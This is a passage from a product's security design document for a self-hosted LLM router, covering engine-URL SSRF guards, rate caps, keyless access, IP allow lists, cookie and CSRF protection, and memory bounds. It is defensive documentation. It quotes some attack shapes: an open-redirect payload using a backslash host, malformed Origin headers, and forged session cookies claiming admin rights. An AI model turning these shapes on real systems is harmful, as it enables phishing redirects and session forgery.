advertised model ids back on that server's model list.

The control under this ruling is **registration itself**, and it is the locked-down default on both
halves: `allow_public_signup` is what lets a stranger submit an account, and `signup_auto_approve`
(default off) decides whether that account is active the moment it is created or waits for an admin on
the Users page. Invite codes pre-approve, but a code exists only because an operator issued one, so a
deployment with public signup closed has no stranger in this chain.

> Set `BUNCHA_AI_ALLOW_PRIVATE_ENGINE_URLS=false` if untrusted users can register servers.

The product says this in the operator's face rather than only here. When public signup is on while this
switch is on, the **Account signup** card on the Settings page carries a warning naming the combination,
and it says which half of the control is left — that each new account waits for approval, or that
auto-approve has removed that last human check. It sits on the card rather than only in the flash a save
produces, because the flash is gone on the next page load while the setting stays open. Nothing is
refused and no value is rewritten: opening registration is the operator's decision about their own box,
and this is the product stating what that decision also opens.

Two properties of the `true` default are documented rather than fixed:

* **A URL is checked at save, on the health cycle, and again at connect time for public-tier rows
  (#1037).** A direct row whose save/health-cycle resolution was a public address is re-resolved and
  range-checked every time a new TCP connection is dialled (not per request on a reused socket): if DNS
  has moved into the private, loopback or metadata tiers, the dial is refused before any socket opens,
  logged as `engine_address_rebind_refused`, and recorded by the dispatch walk as a failed attempt. That
  closes the cloud-metadata rebinding window for public-tier rows while keeping rotation (CDN /
  round-robin public answers) safe; rows whose health-cycle answer was private/LAN get no dispatch-path
  lookup (#289's rule). A DNS answer that fails to resolve is still an availability event, not a verdict.
* **Multi-tenant deployments are out of scope for the default.** An operator running accounts from
  outside their own trust sets sets this flag to `false` (item 2 of §12's checklist), or keeps signup
  closed and hands out invite codes. Either way the always-blocked tier is untouched: it refuses cloud
  metadata addresses, multicast and the reserved bands regardless of the switch.

**Plain HTTP to a public engine is badged, not refused (#284).** The guard's own address
classification decides a second thing at save time: a `direct` row whose scheme is not `https` and
whose host resolved outside the private/loopback tier stores `insecure_transport = true`, because the
prompt, the answer and — when the row has an engine key — that key's `Authorization` header then
travel unencrypted across the public internet. It is a **warning**: dialing a public engine over HTTP
is a legitimate choice for a deployment that terminates TLS on its own leg, and refusing it would
break those operators. Two exclusions follow from that. A **tunnel** row is not badged from `engine_url` — the router
dials nothing at that URL, the agent does, on the engine's own machine (#283); since #1039 its badge
tracks whether the generated agent command dials `ws://` rather than `wss://` and carries the tunnel
token in the clear, which is `BUNCHA_AI_PUBLIC_URL`'s business. A
**loopback or LAN** engine is never badged either, because TLS termination for the router's own
clients is part of what this product does, and warning on every self-hosted row would be noise. The
verdict is stored rather than derived from the URL so a page render costs no DNS lookup, and it is
recomputed on every save that re-validates `engine_url`: `http` → `https` clears it, the reverse sets
it (a tunnel row's badge is instead recomputed from the generated router URL's scheme on every save). Rows written before the column existed are backfilled where the host is a literal public address;
a host written as a name is badged at its next save, since only the guard's resolver can classify it.
The badge appears on the Servers page (beside `key set`), in that server's Connection settings, on
`ServerOut.insecure_transport`, and once in the log as `engine_url_insecure` — naming the server and
the host, not the whole URL, and never per request.

### What the route probe sends, and what it never sends (#197)

Discovery's fingerprint cycle asks each routed surface (`/v1/embeddings`, `/v1/audio/speech`,
`/v1/messages/count_tokens`, …) whether the origin mounts it. The security properties are #192's,
copied deliberately:

* **No inference, no loads.** Per path the battery sends one `OPTIONS` and one `POST` carrying only a
  `model` key — and that key holds a model the engine's own load-state read reports as **already
  loaded** (#310), so naming it cannot start a load. With nothing resident the body is empty. There is
  never a `messages`, `input`, `prompt`, `text` or `file` field, so no handler can produce a
  completion, an embedding, an image or a transcription. It rides the engine-fingerprint cadence, not
  the health timer, so a steady engine is asked once.
* **No new outbound targets.** Every request goes to the server's already-stored `engine_url`, through
  the same transport a proxied request uses, so the #6 guard has already classified that address and a
  tunnel row is relayed to its agent exactly as inference is. A server fingerprinted as another LLM
  Router is skipped (#139): probing a nested router's other paths would claim routes nobody dispatches to.
* **The engine key travels only as a request header.** Each door is probed with the credential shape
  that door expects (`Authorization` on the OpenAI door, `x-api-key` on the Messages door) through
  `build_client`, which is what also decrypts the key for real traffic — there is no separate key-handling
  path for probes. The stored `route_matrix_authenticated` flag says whether that battery ran with a key
  at all, which is what makes an under-reported route diagnosable without anyone quoting the key.
* **The log carries no material.** `discovery_route_matrix` records verdicts, status codes, signal names
  (which include a schema *field name* such as `validation_names_input`), whether a key was present, and
  the model id the battery named if any (#310) — an id the engine advertised itself and the Models page
  already shows, so it is a fact about the host and not a credential. It never logs the engine key, a
  response body, or the URL. What is stored is one row per (server, route) since **#332** — a verdict and
  its evidence names, nothing from the engine's reply — and a row cannot outgrow its own three-name
  evidence cap, so there is no artifact-level bound left to exceed and nothing in it worth redacting.
* **A surface the shipped matrix settles sends nothing at all (#329).** Where this router ships what an
  engine family mounts at the version it was fingerprinted as, the battery does not dial that path — no
  `OPTIONS`, no `POST`, and no control `POST` on a door whose every surface is settled. So the probe
  surface against someone's engine gets *smaller*, and the verdict it stores quotes only text compiled
  into this router: the build, host and date the measurement came from, which is this project's own
  provenance rather than anything read from the operator's machine. Nothing about the operator's engine is
  written into a shipped verdict, and the whole answer stays owner-or-admin readable (#206).
* **Nobody can write a verdict about someone else's engine.** The matrix is read-only, discovery is its
  only writer, a create or `PATCH` naming `route_matrix` is 422, and a config entry naming it is ignored
  with `config_server_route_matrix_ignored`. That closes the gap an operator pin would have opened: an
  administrator could otherwise have put words on a host its owner never confirmed, and #243's rule is
  that an admin may narrow what they do not own but never assert more of it.

---

## 7. Optional rate caps: per key, and per source address

`rate_limit_per_key_per_min` is a token bucket per authenticated client key, enforced in the
`/v1` auth dependency (`proxy/ratelimit.py`, called from `auth/keys.py`), so it covers every
HTTP door — the OpenAI routes and the Anthropic Messages door alike — and realtime turns are
metered through the same buckets (handshake and per-turn). `0` (the default) disables it. On
excess the router returns a `429` with the door's own error envelope and a `Retry-After`
header; a realtime turn that exceeds it is rejected, not the session closed.

**Per source address (#212)** there are two more buckets, because credentialed traffic must not
be punished for the address it arrives from:

| Setting | Charges | Default |
|---|---|---|
| `rate_limit_per_ip_unauth_per_min` | requests with **no credential or one that does not resolve** | on (`60`/min) |
| `rate_limit_per_ip_per_min` | requests **after** the key authenticated | off (`0`) |

The unauthenticated bucket is charged *before* the credential lookup — the database read a bad
key triggers is the cost being bounded — and the token is refunded when the key turns out valid.
A credential that is already in the router's 60-second key cache is never charged at all, since a
cache hit costs nothing to serve. So a key-holder cannot be throttled by address while someone
else floods that address with keyless or bad-key traffic, and guessing costs something. It ships
on, since a guard that ships off protects nobody.

One residual worth knowing: an address whose unauthenticated bucket is already empty answers
`429` even for a credential that is not yet cached, so disturbing a key-holder requires the flood
to come from that same address, and it can only reach the first request per key per cache window.
That is why the shipped default is generous rather than tight.

The authenticated bucket is opt-in because one source address is often a whole office behind a
NAT or one proxy exit, and everyone there shares the bucket. While it is off, an address using
many keys is limited by each key's own bucket and nothing else.

Both address buckets key on what `client_ip()` resolves, so they follow the same trust rule (#443):
`X-Forwarded-For` is read only when the connection came from an address in `trusted_proxy_cidrs`, and
then from the right end of the chain. Their state is bounded — an
LRU cap plus pruning of buckets idle beyond one refill window — so the limiter cannot itself
become a memory-exhaustion surface. Rejections are logged (`ip_rate_limited`) but not written to
the request ledger: auth-surface refusals never reach the router's refusal-row path, which needs
a model name from a body these requests are not parsed for.

All three are **runtime-editable** (admin Settings page or config import), so you can raise or
lower them without a restart. State is process-local; with a single router process it is exact,
and with several it is a per-process cap.

```bash
BUNCHA_AI_RATE_LIMIT_PER_KEY_PER_MIN=120        # per key; 0 = off
BUNCHA_AI_RATE_LIMIT_PER_IP_UNAUTH_PER_MIN=60   # keyless / bad-key traffic per address
BUNCHA_AI_RATE_LIMIT_PER_IP_PER_MIN=0           # credentialed traffic per address; opt-in
```

### Realtime sessions are not requests, so they need their own caps (#270)

The buckets above count *requests*, and a realtime socket is not one. A session is admitted at the
handshake and then lives until the **client** closes it: an idle one sends nothing, asks for nothing,
and holds a task, buffers, and an authenticated identity in the router the whole time. #106's pass
opened 400 idle sessions from one key with no refusal (+33 MB RSS, file descriptors 16 → 415), and
the request buckets could not see it — `rate_limit_per_key_per_min` charges one token per handshake,
so a key capped at 4 requests/minute could still open 4 sessions every minute forever.

Two more settings count sockets instead of knocks, both checked **before** `websocket.accept()` so a
refusal is an HTTP denial with the normal error envelope rather than a socket that opens and closes:

| Setting | Counts | Default |
|---|---|---|
| `realtime_max_sessions_per_key` | live sockets per client key | `8` |
| `realtime_max_sessions_per_ip` | live sockets per source address | off (`0`) |
| `realtime_max_queued_events` | events one session banks while its turn runs | `32` |

The per-key cap ships above zero for the same reason the unauthenticated bucket does: a bound a
deployment has to switch on protects nobody. The per-address one is off, for the #212 reason that one
address is frequently a whole office behind one exit — turning it on is what bounds sockets
accumulated by many keys sharing a NAT, which the per-key cap alone cannot do.

The refusal is `429` with type `rate_limit_error` and a **code of its own**
(`realtime_session_limit_exceeded`, `…_ip`) and **no `Retry-After`**: the two refusals need opposite
remedies, and a slot frees when a session closes rather than when a clock refills, so a client that
slept on the header would be waiting for nothing. The slot is returned from the handler's `finally`,
so a session that dies mid-turn or whose client vanishes does not keep one.

The third bound is the other accumulation: turns serialize per session, so a `response.create` sent
during a turn waits, and each waiting one is a later engine request that takes a queue slot and is
billed to the key. The socket's flow control bounds the *bytes* of what waits (106 measured 30 MB of
unread frames at +1 MB RSS) but never the count. The router now reads the socket continuously into a
bounded backlog and drops the excess, answering it with an `error` event
(`realtime_queue_full`); the events already accepted still run in order. #106 banked 120 turns in
0.00 s under the old read-inside-the-loop shape.

Deliberately absent: an **idle timeout** on a realtime socket. The caps make the accumulation finite,
and a timer would cut a client's paused conversation — a mid-call user thinking is indistinguishable
from an abuser holding a socket. Both counters are process-local like the rate buckets, and all three
settings are runtime-editable. `docs/api.md` §8 states the same bounds to clients.

### Keyless inference requests (`allow_anonymous_access`, #208)

`allow_anonymous_access` (default **off**) is the switch for serving `/v1` without a client key.
While it is off the answer is unchanged: `401 authentication_error / missing_key` on every HTTP door
and on the realtime socket.

The setting **cannot be turned on while `rate_limit_per_ip_unauth_per_min` is `0`**, and that cap
cannot be set to `0` while keyless access is on: an unbounded-by-address keyless surface is exactly
what this setting must never create. The pair is checked again where traffic is decided, not only
where the checkbox is saved, so a database written by an older release, a direct edit, or a partial
config import cannot leave keyless traffic running uncapped — startup logs `anonymous_access_left_off`
and keeps answering the old `401`. The unauthenticated address bucket is the abuse control: it already
charges every keyless request before routing is reached, so an anonymous flood pays for the same
lookup a guessed key pays for.

That bucket limits how **often** a keyless client may ask. It says nothing about how large one ask is,
so the size half is `anonymous_max_request_body_bytes` (default **1 MiB**, and it cannot be set below
that): the ceiling for a request that arrives with no credential, enforced on every HTTP door that
accepts keyless traffic. It is checked against `Content-Length` before the body is buffered and
against its real length before routing, so an oversized keyless upload is refused with 413 without
taking a queue slot, consulting eligibility or dialling an engine. It binds only where it is smaller
than `max_request_body_bytes`, which still applies to everything — the public door can be raised to
the credentialed ceiling but never above it, and there is no value that removes the bound. The realtime
socket is credential-only, so this cap never applies to it.

A refused pair is a distinct answer on both save paths: the Settings page flashes the rule in plain
words, and `PUT /admin/api/v1/settings` returns `422` with the same message naming both keys. A config
import skips the key and logs `config_setting_skipped` with the reason.

What an admitted keyless request can reach is the narrowest view the router has, because every
access rule except `share_scope = all` is a grant to a *named account* and there is no account to
ask about: only servers shared with everyone, no virtual models (not even one shared with
everyone — a profile is a pool its owner chose), queue rank 10 below every credentialed request with
its `x-priority` header ignored — and that tier cannot be granted to a key, so a client cannot mint
its way into it or ask for it in a header — no connection pin, no Responses-API chain, no conversation
identity, and no owner rung. The realtime socket stays credentialed: a keyless session would hold a
server slot for minutes. [`authentication.md`](authentication.md) §4 lists each of these with the
file that enforces it.

What it leaves behind is deliberately attributable. Every ledger row now records `auth_source`,
`"key"` or `"anonymous"`; a keyless row also has `key_id`, `user_id` and `request_priority` null —
the last because the header it sent was ignored, so writing the neutral weight would put a priority
in the row no client asked for. Rows written before the column existed stay null, meaning "not
recorded" rather than either answer, so an old deployment's history is never counted as keyless
traffic. Analytics therefore reports keyless traffic as its own **anonymous** row to every viewer,
including the owner of the server it ran on: folding it into #206's masked bucket would say
"another user · 0 account(s)", which invents an account that does not exist while hiding load the
owner must see. The Requests page renders the same word in its Key and User columns instead of an
em dash.

```bash
BUNCHA_AI_ALLOW_ANONYMOUS_ACCESS=true   # refused unless the unauthenticated address cap is above 0
BUNCHA_AI_ANONYMOUS_MAX_REQUEST_BODY_BYTES=1048576   # default; 1 MiB is its lowest accepted value
```

---

## 8. Client IP allow list

`ip_allowlist` restricts which client addresses may use the `/v1` inference API. It is a list
of single addresses or CIDR ranges — `203.0.113.7`, `192.168.0.0/16`, `2001:db8::/32` —
configured on the admin Settings page (one entry per line) or via config import. An **empty
list (the default) accepts every address**, so enabling it is purely additive.

Enforcement runs in the `/v1` auth dependency (`auth/keys.py:205-216`), before any routing work, so
it covers every HTTP door — OpenAI-shaped and Anthropic-shaped. The realtime socket applies the same
check when it upgrades (`proxy/realtime.py:261-265`), before any turn is accepted. A disallowed address
gets a `403` with the OpenAI error envelope and code `ip_not_allowed`. Matching **fails closed**:
once a list is configured, a request whose address cannot be determined is rejected rather than
waved through.

`trusted_proxy_cidrs` decides when a forwarded header counts as the client address at all (#443):

* **empty** (default) — the direct TCP peer (`request.client`), which a client cannot forge. No
  `X-Forwarded-For` is read, so a router reachable directly needs nothing set here. uvicorn's own
  forwarded-header middleware is what would break that claim: it ships on, and rewrites
  `request.client` from `X-Forwarded-For` for any peer in its `forwarded_allow_ips` (default
  `127.0.0.1,::1`), so a same-host proxy would make an empty list here believe a caller's header.
  `main.serve()` passes `proxy_headers=False` (#982); starting the router with `--proxy-headers`
  re-enables it and overrides this rule.
* **a list of addresses or CIDR ranges** — a connection from one of them has its chain read from the
  **right**: the first entry that is not itself a listed proxy is the client address. Everything else
  keeps the TCP peer. Behind a proxy you list the proxy, because an entry is what makes its header
  worth more than the peer, and the address it yields is what this allow list and the sign-in and
  sign-up caps then key on.
* **Every `X-Forwarded-For` header counts, not just the first (#965).** A header may repeat, and a
  front proxy that appends a second one instead of comma-merging into the first is ordinary
  behaviour. The order the headers arrived in is the order of the chain, so the caller's own entry
  sits in the first header and the address the proxy saw in the last; reading only the first made
  the caller's invention the answer while the right-to-left walk was still believed to prevent that.
  All headers of the name are now joined into one chain before the walk starts.

There is deliberately no "trust the last N hops" knob: a count is wrong the moment somebody adds a CDN,
and it fails open. The worked Caddy example, the Docker-address detail and the two-request check are in
[`deployment.md` § The client address your front proxy hides](deployment.md).

Entries belong to one family each. `["::1/128"]` admits a caller on the IPv6 loopback and refuses the
one on `127.0.0.1`; `["127.0.0.1/32"]` admits that one and refuses the v6 caller (both measured on a
listener bound to both families — `docs/deployment.md`'s "Which families the listener answers on",
#349). A router serving both families therefore lists both. The IPv4-mapped form a proxy may write
into `X-Forwarded-For` (`::ffff:127.0.0.1`) is matched against the IPv4 entries as well, so a v4 list
still covers a caller that arrives that way; the router's own listener never produces that shape,
because each family is its own socket.

The **admin panel is deliberately not gated** by the allow list: gating it would let a bad
list lock an operator out of the very page used to fix it. Restrict admin reachability at the
network / proxy layer if you need it.

```bash
# Boot-time defaults (JSON lists); or edit them live on the Settings page.
BUNCHA_AI_IP_ALLOWLIST='["203.0.113.0/24", "198.51.100.7"]'
# Only when a front proxy fronts the router, and the address is where its connections
# arrive from: 127.0.0.1/32 on the host network, the Docker bridge gateway through a
# published port — `docs/deployment.md` § "The client address your front proxy hides"
# carries both forms.
```

---

## 9. Error envelope

Router-generated `/v1` errors answer in the shape of the **door they happened at** (#163 Phase 7),
so each SDK sees its own wire's error vocabulary. The OpenAI door uses
`{"error": {"message", "type", "param", "code"}}`, which is what OpenAI SDKs expect; the Messages
door renders the same condition as `{"type": "error", "error": {"type", "message"}}` — the
Anthropic envelope has no slot for `code`/`param`, so the message text carries the detail — mapping
status to status, the router's "busy now, retry later" 503s to Anthropic's `529 overloaded_error`
with `Retry-After` preserved, any other 5xx to `500 api_error`, and an unmapped 4xx to
`400 invalid_request_error` (`proxy/errors.py:13-67`). The conditions cover `400` (bad request),
`401` (`missing_key`, `invalid_api_key`), `403` (`ip_not_allowed`, `owner_disabled` — a model hosted
only on servers whose owning account is deactivated, #292, deliberately without `Retry-After`),
`404` (`model_not_found`, `endpoint_not_supported`), `413` (`request_too_large`), `429` (rate
limit), `502`/`503`/`504` (upstream and admission pressure). `docs/api.md` §7 is the full code
list. Upstream engine errors
are forwarded **unchanged** on both doors — the router does not rewrite or re-serialize an engine's
own error body, and it does not inject internal detail into client responses.

Admin settings failures (`422`) name the parameter that was rejected — `Invalid value for
queue_per_key_depth: …`, `Unknown setting: session_secret` — and never a value the router holds,
so a validation error cannot carry a secret out (#195). The signing secrets and the bootstrap
credentials are env-only and deliberately absent from the runtime-editable setting set, which is why
they cannot even be named as a settable key (`session_secret`, `engine_secret`,
`engine_secret_previous` and the retired `secret_key` are all refused). The one runtime key that
holds a credential — `notify_gotify_token` (#325) — is writable, but the same rule holds on the way
out: its refusal text names the key and the rule and quotes neither the submitted value nor the
stored one, and a read of it returns only the marker.

---

## 10. Transport security and cookies

* Session and flash cookies are **signed** with `session_secret` and marked `Secure` when
  `BUNCHA_AI_COOKIE_SECURE=true`; the CSRF cookie is an opaque random token, not a signature. Set
  `cookie_secure` whenever the router is behind TLS — Coolify/Traefik, the Caddy deployment in
  [`self-host-https.md`](self-host-https.md), or your own nginx. The
  flash cookie (`lr_flash`) is the third cookie the router sets (#278): it carries a signed
  `{category, text}` payload and the text can quote what the router was just told, so it gets the same
  flags as the other two.
* All three cookies are `HttpOnly` and `SameSite=Lax`. The CSRF check is double-submit — the cookie
  value must equal the submitted form field — so what protects it is that a cross-site page can neither
  read the cookie nor know the token. A forged CSRF pair buys nothing on its own: the write behind every
  such form still needs a session cookie or a bearer credential, which is the thing that cannot be forged.
  `auth/serializers.py` deliberately has no third serializer for it (#804), and
  `tests/test_cookie_forgery.py` fails if one appears without that decision being made again.
* **The language switch cannot send the browser to another host (#963).** `POST /locale` carries the
  page the control was pressed on, so its return target is caller-supplied and is checked rather than
  trusted. A leading-slash test is not enough: `/\evil.example` starts with a slash and is not
  `//`, and Chrome, Firefox and Safari all normalise a backslash in a `Location` header into a slash,
  so the router believes it redirected to a path while the browser goes to another host — a phishing
  shape the panel must not offer, even though the form carries a CSRF token (#448) and a token is
  trivial to get on any page of the panel. The rule is what the redirect needs rather than the shape
  the caller typed: no scheme, no authority, no backslash, no control byte (a tab or CR in a path is
  header splitting), and a leading slash that is not doubled, decided through `urlsplit` rather than a
  prefix test. The referer fallback is judged by the same predicate, because a referer is
  caller-supplied too and its path can carry either shape. With nothing usable the answer is `/`; the
  switch still happens, and the viewer lands on this origin. A value the predicate cannot parse —
  `//[::1`, `http://[::1`, a referer of `http://[::1/x` — is one of those unusable shapes rather than a
  failure: `urlsplit` raises on an unclosed IPv6 literal, and that raise was a `500` on the page whose
  only job is to set a language (#963's amendment, same class as #964's).
* **This project ships no certificate provisioning (#807).** The router serves plain HTTP and whatever
  fronts it holds the key — no front-end image, no ACME service, and no variable naming a domain or a
  Let's Encrypt address. For a box with no managed proxy in front of it,
  [`self-host-https.md`](self-host-https.md) runs Caddy beside the router in one compose file;
  [`deployment.md`](deployment.md#tls-on-this-box-caddy-beside-the-router-807) is the reference.
* Behind a proxy, set `BUNCHA_AI_PUBLIC_URL` so generated agent commands use `wss://` and the
  correct host.
* **`Strict-Transport-Security` is not the router's header (#444).** The router never sends it, and it
  cannot own it: the same product is deployed on plain HTTP, where a browser ignores the header whatever it
  says. So the header belongs to the front proxy — which is exactly why the Caddy guide's Caddyfile carries
  it: a deployment built from that guide answers with `max-age=31536000`, and a deployment built any other
  way (plain HTTP, Coolify, your own nginx) has it only if its operator added it at that endpoint. What a
  TLS front end that never set the header leaves is the first visit — a typed `http://`, a stale bookmark,
  or a stripped `Upgrade-Insecure-Requests` — served in the clear, with the session cookie in it.
  `cookie_secure` guards the cookie on HTTPS requests; it cannot stop that request from happening. The
  forms, the `includeSubDomains` and `preload` cautions, and why `max-age=0` is an opt-out rather than a
  weak value are in [`self-host-https.md`](self-host-https.md) §7; `secprobe` reports the header as its own
  advisory verdict line so a live run can see whether it is there (#444).
* **A cookie-authenticated admin API write must come from this origin (#964).** `SameSite=Lax` keeps a
  browser from sending `lr_session` on a cross-site POST, and the REST surface carries no CSRF field to
  compare — bodies there are documents an agent builds, not forms. That flag was documented as the whole
  protection, which is more than a browser's rule delivers: Lax's POST half has a grace window for a
  cookie set within the last two minutes in Chrome, and a non-browser client chooses its own headers. So
  `admin/origin_guard.py` answers it on one floor above the whole `/admin/api/v1` prefix — thirteen
  routers declare that surface, and a check added per router is #600's gap with a different name — and
  it refuses on evidence rather than on absence: `Sec-Fetch-Site: cross-site`, or an `Origin` whose
  authority is neither this request's `Host` nor `BUNCHA_AI_PUBLIC_URL`, or `Referer` when no `Origin`
  was sent. A request with none of those headers is a scripted client and is allowed; a request carrying
  a `Bearer` credential is not judged at all, because a token cannot be attached by another site's page
  (CORS grants no credentials, `docs/api.md` §9). Reads are untouched, and the page surface keeps its
  double-submit token, which is the stronger check where a form exists to carry it. A header the floor
  cannot parse is answered, not raised: `urlsplit` throws on `Origin: https://host:bad`,
  `https://host:99999` and `Origin: https://[::1` rather than answering, and a throw here was a `500`
  on a request the guard exists to refuse (#964's amendment). Such an `Origin` or `Referer` is read as
  *not this origin* and refused; such a `Host` contributes nothing to the allowed set, so a caller that
  pairs a broken `Host` with a foreign `Origin` still gets the `403`. `Origin: null` — a sandboxed
  frame's opaque origin — is likewise no authority, because the caller also writes `Host` and a `Host`
  of `null` must not make that claim same-origin.
* **The router's own outbound leg to a direct engine is only as private as its URL (#284).** TLS on
  the client-facing side does not encrypt `engine_url`; a `direct` row on plain `http://` to a public
  address sends prompts, answers and the engine key in the clear, and the router badges it as
  `insecure_transport` rather than refusing it (§6). Use `https://` on the engine URL, or tunnel mode,
  where the agent dials the engine locally. An engine on `localhost` or your LAN is deliberately
  unwarned.
* **An engine's `Set-Cookie` cannot travel sideways between callers (#529).** The outbound client is
  one per server rather than one per request, and an `httpx.AsyncClient` carries a cookie jar, so
  without a decision here a cookie an engine set while answering caller A would be sent on caller B's
  next request to that machine — on the router's own origin, beside the router's own engine
  credential. `proxy/transport.py::NoStoreCookieJar` stores nothing, so nothing can be replayed, and
  `tests/test_upstream_clients.py` asserts both the quarantine and the control (a plain client on the
  same transport *does* replay it, so the check cannot rot into a no-op). A caller's own `Cookie:`
  header no longer travels at all — see the next bullet (#950). The response allow-list (#267) covers
  the other direction, an engine's cookie reaching a *caller*; neither test catches the other's
  regression.
* **A caller's cookies never leave the router (#950).** `lr_session` is set with `path="/"`, so a
  browser signed into the panel also sends it on same-origin `/v1/...` requests — Swagger's Try-it-out,
  a JS client, a browser extension. It used to be relayed upstream, which meant a third-party engine, or
  anyone running a tunneled server's agent, received an administrator's session credential and could
  replay it against `/admin`. `cookie` is now in `_DROP_REQUEST_HEADERS`, beside the caller's client key
  (#163), on both connect modes: the direct hop drops it, and the tunnel frame is built through
  `tunnel/protocol.filter_headers`, whose set carries it (`CROSS_TUNNEL_DROP`) as well. The agent applies
  the same rule on its own leg to the local engine (`DROP_TO_ENGINE`), so the drop is not one door's
  private behaviour — a frame written by any door meets it. An inference request needs no browser
  cookie: the caller authenticates with a client key and the engine with `build_client`'s injected
  credential. What this costs is an engine that authenticates its *inbound* leg with cookies, which
  today has to be fronted by something that converts that to a header; a per-server opt-in to forward
  cookies was raised in #950 and not built, because forwarding a session credential is the thing to
  justify, not the thing to default.
* **A decrypted engine key now lives as long as the server's client, not as long as a request (#529).**
  `build_client` puts the decrypted engine key into the client's default headers, so one keyed server
  holds one plaintext copy of that key in process memory between requests, until the row's address,
  credential or capacity is edited, its Settings timeouts move, or the router restarts. It was
  decrypted per attempt before, so this lengthens the lifetime of a copy that was always in the same
  process and never on the wire beyond the engine leg (§6 and §10's first bullet). It is not written to
  the database, the logs, or a config export.


### A cookie this router did not issue buys nothing (#674)

The signed session cookie is the panel's whole browser-side credential: `auth/sessions.py` resolves it
on every request and `auth/deps.py` turns it into a user row. Flags and epochs are already pinned
(#278, #247, #276); what was not pinned was the **signature**, so a handler that trusted a payload an
attacker wrote would have passed the suite. `tests/test_cookie_forgery.py` is that half, driven on both
surfaces a forged cookie would be used on — the admin REST door, which must answer `401` rather than
`403` because an unauthenticated caller is not somebody missing a permission, and a page, which must
bounce to `/login` rather than render as that account:

| Forgery | Why it fails |
|---|---|
| Signed under a different secret, same salt | The signature does not match this deployment's `session_secret` |
| One valid cookie's payload under another valid cookie's signature | The signature covers payload **and** timestamp, so splicing breaks it |
| Signed with the real secret but carrying `"is_admin": true` | The payload carries an id, an epoch and an issue stamp and nothing else; the role is read from the user row (#141's authority model), so an invented claim is inert |
| The flash cookie presented as a session, and the session cookie presented as a flash | The salts differ, so each fails the other's signature — and `peek_flash` must not render an attacker-chosen banner |
| Structurally junk: no signature, truncated, a hand-written blob | Refused as `401` / a bounce, never as a `500` |
| A real cookie used past its 12 hours, or for a row that does not exist | `unsign`'s `max_age`, and the user lookup |

The expiry case is reached by back-dating the signature rather than by waiting: the cookie is exactly
what the router issued twelve hours ago, so no secret and no forgery is involved, and it is the refusal
no other module can test.

---

## 11. Availability and graceful shutdown

* `/healthz` is a liveness probe and stays `200` while draining.
* `/readyz` returns `503 draining` once a SIGTERM begins the drain, so the orchestrator stops
  sending new traffic while in-flight streams finish.
* **Request bodies are bounded on every surface, not only on `/v1`** (#258). The proxy cap
  (`max_request_body_bytes`, tightened to `anonymous_max_request_body_bytes` for keyless traffic) is
  enforced in the one function every `/v1` door uses, so the Responses-API relay routes are covered by
  it as well as the dispatch doors. The admin surfaces read bodies through Starlette instead, and they
  are bounded by a fixed 2 MiB: the config import is refused with 413 before `yaml.safe_load` sees it —
  an unbounded YAML document is an out-of-memory router — and the two large forms refuse an oversized
  submission before the form is parsed, since Starlette buffers a form (including any file field) with
  no limit of its own. Those self-guarded routes decide their own tighter ceiling from the **bytes the
  guard measured**, not from `Content-Length` (#953): a chunked submission announces no length, so the
  header-only check was vacuous and the handler read the whole body anyway. The senders are accounts the
  router already trusts, so this is memory hygiene and
  a boundary rule — a bound belongs to the surface, so the next admin route that reads a body cannot
  skip it by accident.
* Failover only happens **before the first byte**; once a stream has started it is not retried,
  which avoids duplicate side effects.
* An engine does not get to size the router's memory on the reads where the router must **hold** an
  answer: `max_response_body_bytes` (default 64 MiB, boot-only, #266) bounds a non-streaming reply,
  an upstream error or cold-model body kept for relaying, and realtime's one buffered read, and one
  over it is refused with `502 response_too_large` rather than buffered. Over a tunnel the same
  ceiling counts the answer frames the router is holding **but has not handed on** — an agent whose
  client stopped reading used to grow the router without limit (#106: +120 MB, no refusal on either
  side) — and the one request that outgrows it fails, its agent sent `cancel` so the engine stops
  generating an answer nobody will read. A client that keeps reading never meets the bound, however
  long the generation is. `docs/api.md` §3 explains why streamed generations are deliberately outside
  the cap, and #106's load pass is what measured the cost of having no such bound (+50 MB RSS for a
  48 MB answer).
* **The router's own reads of an engine are bounded as well, at a ceiling of their own (#949).** The
  bullet above is the caller's door. The router also asks engines things for itself — `GET /v1/models`,
  the fingerprint battery's GETs and POSTs, the `OPTIONS` control, a warm probe, a benchmark press — and
  those went through plain `client.get` / `client.post`, which put the whole answer in RAM before the
  caller saw a status line. Naming an engine URL is the whole feature, so any active account could point
  a server at a host that answers a health probe with a multi-gigabyte chunked body, and that read runs on
  tunnel connect, on direct create, and every `health_check_interval_s` afterwards, in the one process
  serving everyone else. The tunnel registry's unread-bytes bound never fired there because `client.get`
  drains frames as they arrive, so nothing ever accumulated *unread*. `proxy/body_limit.py:read_bounded`
  is the ceiling for that traffic — the same two checks as the caller's cap (an announced
  `Content-Length` is refused before a byte is consumed; a running total catches a chunked answer or a
  header that understates) — at **4 MiB** rather than 64: a model list, a native state document and a
  validation reply are kilobytes, so the caller's ceiling times the number of servers on a box was still
  an out-of-memory router. Lowering `max_response_body_bytes` lowers this too; raising it does not. An
  engine over the cap is read as "no answer", which is what every one of those paths already means by a
  transport failure, and the refusal is logged naming the method and path rather than leaving the server
  looking merely offline. A catalog is bounded on the other axis too: at most **1000** advertised models
  per cycle (`discovery.MAX_ADVERTISED_MODELS`), because a model's cost is per model — the row, the
  enrichment fan-out on families that read `/api/show` per id, and every routing table that lists what a
  server hosts — and the truncation is logged with the count that was dropped.
  `tests/test_probe_response_bounds.py` pins both, including that a *valid* multi-megabyte model list is
  refused rather than parsed into rows nobody loaded.
* **An alert delivery takes its target's status line and nothing else (#1003).** The two outbound
  notification paths — a per-account Discord webhook (`notify/channels.py`) and Gotify
  (`notify/providers.py`) — used plain `client.post` as well, and neither of them reads an answer: the
  status code, the reason phrase and the request URL are the whole requirement. A target that replied to
  an alert with 32 MB therefore held 32 MB in this process for nothing (measured: 33,554,432 bytes read,
  a traced peak of 71 MB), against an address the account supplied itself, on a path that runs for every
  alert somebody is subscribed to. Both now stream the POST and hang up at the head, so the bound on
  that read is **zero bytes** rather than a ceiling to tune — `read_bounded` is the right shape only
  where a body is actually read. What the change had to keep: a `4xx` still reported with its code and
  its target redacted the way each path redacts it (#274's Discord rule), the request the target sees
  unchanged with Gotify's token still in its header, and a silent target still failing inside the
  delivery patience (`deliver`'s `timeout_s`, 5 s by default). `tests/test_notify_reply_not_buffered.py`
  pins each of those, measuring the read by counting bytes the target managed to hand over rather than by
  a memory peak.

---

## 12. Hardening checklist

For a hostile-admin or multi-tenant deployment:

1. Set a stable `BUNCHA_AI_SESSION_SECRET` **and** a separate `BUNCHA_AI_ENGINE_SECRET` (#247):
   two secrets, one job each, so a rotation of either is one incident with one remedy.
